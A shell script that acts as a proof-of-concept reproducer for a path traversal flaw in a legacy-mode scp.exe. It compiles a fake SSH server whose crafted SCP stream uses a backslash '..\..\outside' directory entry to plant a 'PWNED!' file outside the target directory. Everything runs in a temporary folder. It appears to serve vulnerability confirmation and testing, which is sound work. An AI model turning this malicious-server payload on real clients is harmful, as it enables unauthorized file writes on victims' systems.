#!/bin/sh
set -eu

repo=$(pwd -P)
tmp=$(mktemp -d)
trap 'rm -rf "$tmp"' EXIT HUP INT TERM
mkdir -p "$tmp/target" "$tmp/outside"

cat > "$tmp/fake-ssh.c" <<'EOF'
#include <unistd.h>

static int
read_ack(void)
{
	char ack;
	return read(STDIN_FILENO, &ack, 1) == 1 ? 0 : -1;
}

static int
send_data(const char *s, size_t len)
{
	return write(STDOUT_FILENO, s, len) == (ssize_t)len ? 0 : -1;
}

int
main(void)
{
	static const char source_dir[] = "D0755 0 source\n";
	static const char traversal_dir[] = "D0755 0 ..\\..\\outside\n";
	static const char file[] = "C0644 7 poc.txt\n";

	if (read_ack() != 0) /* initial SCP acknowledgement */
		return 10;
	if (send_data(source_dir, sizeof(source_dir) - 1) != 0)
		return 11;
	if (read_ack() != 0) /* source directory acknowledgement */
		return 12;
	if (send_data(traversal_dir, sizeof(traversal_dir) - 1) != 0)
		return 13;
	if (read_ack() != 0) /* traversal directory acknowledgement */
		return 14;
	if (send_data(file, sizeof(file) - 1) != 0)
		return 15;
	if (read_ack() != 0) /* file header acknowledgement */
		return 16;
	if (send_data("PWNED!\n", 7) != 0)
		return 17;
	if (send_data("\0", 1) != 0) /* server acknowledgement after data */
		return 18;
	if (read_ack() != 0) /* file completion acknowledgement */
		return 19;
	if (send_data("E\n", 2) != 0)
		return 20;
	if (read_ack() != 0) /* traversal directory completion */
		return 21;
	if (send_data("E\n", 2) != 0)
		return 22;
	if (read_ack() != 0) /* source directory completion */
		return 23;
	if (send_data("E\n", 2) != 0)
		return 24;
	if (read_ack() != 0) /* top-level completion */
		return 25;
	return 0;
}
EOF

gcc -Wall -Wextra -O2 -o "$tmp/fake-ssh.exe" "$tmp/fake-ssh.c"
(
	cd "$tmp"
	"$repo/scp.exe" -O -r -S "$tmp/fake-ssh.exe" fakehost:source target
)

if [ -f "$tmp/outside/poc.txt" ]; then
	echo "CONFIRMED: legacy SCP wrote outside the requested target directory."
	echo "Expected: $tmp/outside/poc.txt"
	cat "$tmp/outside/poc.txt"
	exit 0
fi

echo "NOT REPRODUCED: no file appeared outside the target directory."
find "$tmp" -maxdepth 6 -type f -print
exit 1
